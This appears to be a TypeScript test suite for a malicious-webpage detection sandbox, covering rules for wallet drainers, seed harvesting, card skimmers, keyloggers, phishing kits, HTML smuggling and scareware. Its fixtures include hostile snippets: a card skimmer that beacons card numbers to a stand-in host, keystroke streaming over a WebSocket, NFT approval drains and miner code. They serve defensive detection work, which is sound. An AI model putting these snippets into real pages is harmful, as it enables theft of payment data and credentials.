import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { API_PATTERNS, scriptApis, type ApiTag } from '../shared/pageRules/scriptApis';
import { cryptominer, seedHarvest, walletDrainer } from '../shared/pageRules/crypto';
import { cardSkimmer, investmentScam, keylogger, webmailKit, fakeShop } from '../shared/pageRules/credential';
import { antiAnalysis, htmlSmuggling, pushLure, scarewareTrap } from '../shared/pageRules/behaviour';
import { featuresOf } from '../shared/pageRules/features';
import { scriptFeatures, techniqueOf } from '../shared/pageAnalysis';
import { behaviour, cardForm, external, inline, pageCapture as capture, pageCtx as ctx, pageForm as form } from './fixtures/sandbox';

const B64 = (n: number) => 'A'.repeat(n);
/** One hit and one near miss per tag: every API_PATTERNS entry is exercised. */
const CASES: Record<ApiTag, [hit: string, miss: string]> = {
  'wallet-connect': ["await ethereum.request({ method: 'eth_requestAccounts' })", "const accounts = []"],
  'wallet-approval': ['token.approve(spender, ethers.MaxUint256)', 'token.approve(spender, amount)'],
  'wallet-permit': ['const spender = "0x000000000022D473030F116dDEE9F6B43aC78BA3"', 'const permit = true'],
  'wallet-sign': ["provider.send('eth_signTypedData_v4', [a, data])", "provider.send('eth_chainId', [])"],
  'solana-sign': ['await wallet.signAllTransactions(txs)', 'await wallet.signMessage(msg)'],
  'drainer-name': ['const cfg = { drainer: true }', 'const drain = pipe.flush()'],
  'seed-wordlist': ['const W = ["abandon","ability","able","about","above"]', 'const W = ["about","above"]'],
  'key-listener': ["pw.addEventListener('keydown', f)", "btn.addEventListener('click', f)"],
  'input-read': ["const p = document.querySelector('#password').value", "const q = document.querySelector('#search').value"],
  beacon: ["navigator.sendBeacon('/c', d)", "console.log('beacon')"],
  websocket: ["const ws = new WebSocket('wss://x.example')", "const ws = null"],
  'devtools-trap': ['if (window.outerWidth - window.innerWidth > 160) stop()', 'const w = window.innerWidth'],
  'debugger-loop': ['setInterval(function(){debugger;}, 100)', '// debugger statements removed'],
  'key-block': ['if (e.keyCode === 123) e.preventDefault()', 'if (e.keyCode === 13) submit()'],
  'contextmenu-block': ["document.addEventListener('contextmenu', function(e){ e.preventDefault(); })", "document.addEventListener('click', function(e){ e.preventDefault(); })"],
  'webdriver-check': ['if (navigator.webdriver) location.href = "/"', 'if (navigator.onLine) go()'],
  'ip-lookup': ["fetch('https://ipapi.co/json/')", "fetch('/api/json')"],
  'blob-download': ['a.href = URL.createObjectURL(blob); a.download = "invoice.zip"', 'img.src = URL.createObjectURL(blob)'],
  'ms-save-blob': ['navigator.msSaveOrOpenBlob(blob, "x.zip")', 'navigator.saveBlob'],
  'embedded-pe': [`var d = "TVqQAAMAAAAEAAAA${B64(220)}"`, 'var d = "TVqQ"'],
  'embedded-archive': [`var d = "UEsDBBQ${B64(420)}"`, `var d = "UEsDBBQ${B64(20)}"`],
  fullscreen: ['document.documentElement.requestFullscreen()', 'const fullscreen = false'],
  'keyboard-lock': ['navigator.keyboard.lock()', 'navigator.keyboard'],
  beforeunload: ['window.onbeforeunload = () => "stay"', 'window.onload = init'],
  'history-flood': ['for (let i = 0; i < 50; i++) { history.pushState({}, "", "#" + i) }', 'history.pushState({}, "", "/next")'],
  notification: ['Notification.requestPermission()', 'const Notification = null'],
  miner: ['var miner = new CoinHive.Anonymous("key")', 'var mine = true'],
};

describe('script API tags', () => {
  for (const { tag } of API_PATTERNS) {
    it(`${tag}: one hit, one miss`, () => {
      const [hit, miss] = CASES[tag];
      assert.ok(scriptApis([inline(hit)]).some((a) => a.tag === tag), `hit: ${hit}`);
      assert.ok(!scriptApis([inline(miss)]).some((a) => a.tag === tag), `miss: ${miss}`);
    });
  }

  it('labels name a script by origin only', () => {
    const uses = scriptApis([inline('navigator.sendBeacon(1)'), external('https://cdn.example.org/a.js', 'new WebSocket(u)')]);
    assert.deepEqual(uses.map((u) => u.label), ['inline script 1', 'script from cdn.example.org']);
  });

  it('a debugger trap pushes obfuscated code to the medium threshold', () => {
    const f = scriptFeatures('eval(atob(x)); eval(atob(y)); eval(z); setInterval(function(){debugger;}, 50)');
    assert.ok(f.flags.includes('debugger-trap'));
    assert.ok(f.score >= 5);
  });
});

const DRAINER = `await ethereum.request({method:'eth_requestAccounts'}); await nft.setApprovalForAll(OP, true);`;

describe('crypto rules', () => {
  it('wallet APIs alone (a real dApp) are low and not a technique', () => {
    const s = walletDrainer(ctx(capture({ finalUrl: 'https://app.example-dex.org/', title: 'Example DEX' }), [inline(DRAINER)]));
    assert.equal(s[0].severity, 'low');
    assert.equal(techniqueOf(s[0]), null);
  });

  it('approvals + a claim lure + a crypto brand on a foreign host is high', () => {
    const c = capture({ finalUrl: 'https://opensea-claim.example.net/', title: 'OpenSea | Claim your airdrop', text: 'You are eligible for the airdrop. Claim your airdrop now.' });
    const s = walletDrainer(ctx(c, [inline(DRAINER)]));
    assert.equal(s[0].severity, 'high');
    assert.equal(techniqueOf(s[0]), 'Crypto wallet drainer');
    assert.ok(s[0].evidence!.some((e) => /presents itself as opensea/.test(e)));
  });

  it('a claim lure read from the page’s machine translation counts and says so', () => {
    const c = capture({ finalUrl: 'https://x.example.net/', title: 'Airdrop', text: 'Verbinden Sie Ihr Wallet: Airdrop abholen!' });
    assert.equal(walletDrainer(ctx(c, [inline(DRAINER)]))[0].severity, 'low', 'no foreign-language patterns of its own');
    const s = walletDrainer({ ...ctx(c, [inline(DRAINER)]), translation: { text: 'Connect your wallet: claim your airdrop!', languageName: 'German' } });
    assert.equal(s[0].severity, 'medium');
    assert.ok(s[0].evidence!.some((e) => /wording \(machine-translated from German\)/.test(e)));
  });

  it('twelve recovery-word fields are a high seed-harvest finding; a page that only mentions a recovery phrase is nothing', () => {
    const words = Array.from({ length: 12 }, (_, i) => ({ tag: 'input', type: 'text', name: `word${i + 1}`, autocomplete: null }));
    const s = seedHarvest(ctx(capture({ text: 'Import your wallet: enter your 12-word recovery phrase', forms: [form({ inputs: words, hasPassword: false, hasEmail: false })] })));
    assert.equal(s[0].severity, 'high');
    assert.equal(s[0].confidence, 'high');
    assert.deepEqual(seedHarvest(ctx(capture({ text: 'Never share your recovery phrase with anyone.' }))), []);
  });

  it('a miner script is medium', () => {
    assert.equal(cryptominer(ctx(capture(), [inline('var m = new CoinHive.Anonymous("k"); m.start();')]))[0].severity, 'medium');
    assert.deepEqual(cryptominer(ctx(capture(), [inline('var a = 1')])), []);
  });
});

describe('credential rules', () => {
  const skim = `document.addEventListener('change', () => { const n = document.querySelector('#cardnumber').value; navigator.sendBeacon('https://cdn-stats.example.org/c', n); });`;

  it('a third-party script that reads card fields and beacons is high; the same code inline is medium; no card form is nothing', () => {
    assert.equal(cardSkimmer(ctx(capture({ forms: [cardForm()] }), [external('https://cdn-stats.example.org/s.js', skim)]))[0].severity, 'high');
    assert.equal(cardSkimmer(ctx(capture({ forms: [cardForm()] }), [inline(skim)]))[0].severity, 'medium');
    assert.deepEqual(cardSkimmer(ctx(capture({ forms: [form()] }), [inline(skim)])), []);
  });

  it('keystroke streaming by the page’s own script on a credential page is medium; a third-party analytics script is not', () => {
    const kl = `pw.addEventListener('keyup', e => ws.send(e.key)); const ws = new WebSocket('wss://relay.example.net');`;
    assert.equal(keylogger(ctx(capture({ forms: [form()] }), [inline(kl)]))[0].id, 'sandbox-keylogger');
    assert.deepEqual(keylogger(ctx(capture({ forms: [form()] }), [external('https://static.analytics.example.com/replay.js', kl)])), []);
    assert.deepEqual(keylogger(ctx(capture(), [inline(kl)])), [], 'no credential field: nothing');
  });

  it('a Roundcube look is nothing alone; posting elsewhere makes it medium, two extra facts high', () => {
    const rc = (x: Parameters<typeof form>[0] = {}) => capture({ title: 'Roundcube Webmail :: Welcome', forms: [form({ inputs: [{ tag: 'input', type: 'text', name: '_user', autocomplete: null }, { tag: 'input', type: 'password', name: '_pass', autocomplete: null }], ...x })] });
    assert.deepEqual(webmailKit(ctx(rc())), [], 'a company’s own Roundcube');
    const cross = { crossSite: true, actionHost: 'collect.example.org', actionUrl: 'https://collect.example.org/next.php', actionPath: '/next.php' };
    const s = webmailKit(ctx(rc(cross)));
    assert.equal(s[0].severity, 'high', 'posts elsewhere and to a kit endpoint');
    assert.equal(webmailKit(ctx(rc({ crossSite: true, actionHost: 'collect.example.org', actionUrl: 'https://collect.example.org/login', actionPath: '/login' })))[0].severity, 'medium');
  });

  it('fake shop and investment wording only grow with other traits', () => {
    const links = Array.from({ length: 6 }, (_, i) => ({ kind: 'link' as const, text: `Product ${i}`, target: null, targetHost: null, visible: true }));
    assert.equal(fakeShop(ctx(capture({ text: 'Closing down sale: 90% off everything!' }, { actions: links })))[0].severity, 'low');
    assert.equal(fakeShop(ctx(capture({ text: 'Closing down sale: 90% off everything!', forms: [cardForm()] }, { actions: links })))[0].severity, 'medium');
    assert.deepEqual(fakeShop(ctx(capture({ text: '20% off this week' }, { actions: links }))), []);
    assert.equal(investmentScam(ctx(capture({ text: 'Guaranteed returns of 5% daily. Pay with Bitcoin only.' })))[0].severity, 'medium');
    assert.equal(investmentScam(ctx(capture({ text: 'Guaranteed returns? No investment guarantees returns.' })))[0].severity, 'low');
  });
});

describe('behaviour rules from scripts', () => {
  it('three anti-analysis tricks are medium; right-click blocking alone is low', () => {
    const s = antiAnalysis(ctx(capture(), [inline("setInterval(function(){debugger;},100); if (navigator.webdriver) stop(); if (e.keyCode === 123) e.preventDefault();")]));
    assert.equal(s[0].severity, 'medium');
    const one = antiAnalysis(ctx(capture(), [inline("document.addEventListener('contextmenu', e => e.preventDefault())")]));
    assert.equal(one[0].severity, 'low');
    assert.equal(antiAnalysis(ctx(capture({}, { behaviour: behaviour({ contextMenuBlocked: true }) })))[0].severity, 'low');
  });

  it('an embedded archive offered as a blob download is HTML smuggling (high); a blob download alone is nothing', () => {
    const smug = `var d = "UEsDBBQ${B64(500)}"; var b = new Blob([atob(d)]); a.href = URL.createObjectURL(b); a.download = 'invoice.zip'; a.click();`;
    const s = htmlSmuggling(ctx(capture(), [inline(smug)]));
    assert.equal(s[0].severity, 'high');
    assert.equal(techniqueOf(s[0]), 'HTML smuggling');
    assert.deepEqual(htmlSmuggling(ctx(capture(), [inline('a.href = URL.createObjectURL(b); a.download = "report.csv"')])), []);
  });

  it('traps with tech-support wording are high; a single trap without wording is nothing', () => {
    const trap = 'document.documentElement.requestFullscreen(); navigator.keyboard.lock();';
    const s = scarewareTrap(ctx(capture({ text: 'Windows Defender alert: your computer has been infected. Call support +1 888 555 0100 now.' }), [inline(trap)]));
    assert.equal(s[0].severity, 'high');
    assert.deepEqual(scarewareTrap(ctx(capture(), [inline('video.requestFullscreen()')])), [], 'a video player');
    assert.equal(scarewareTrap(ctx(capture({}, { behaviour: behaviour({ historyLength: 40 }) }), [inline('el.requestFullscreen()')]))[0].severity, 'low');
  });

  it('“click Allow” wording with a notification request is a push lure; either alone is nothing', () => {
    const s = pushLure(ctx(capture({ text: 'Click Allow to confirm that you are not a robot' }), [inline('Notification.requestPermission()')]));
    assert.equal(s[0].id, 'sandbox-push-lure');
    assert.deepEqual(pushLure(ctx(capture({ text: 'Click Allow to confirm that you are not a robot' }))), []);
    assert.deepEqual(pushLure(ctx(capture({ text: 'Get alerts' }), [inline('Notification.requestPermission()')])), []);
  });

  it('the feature pass is computed once per context', () => {
    const c = ctx(capture({ forms: [form()] }));
    assert.equal(featuresOf(c), featuresOf(c));
  });
});
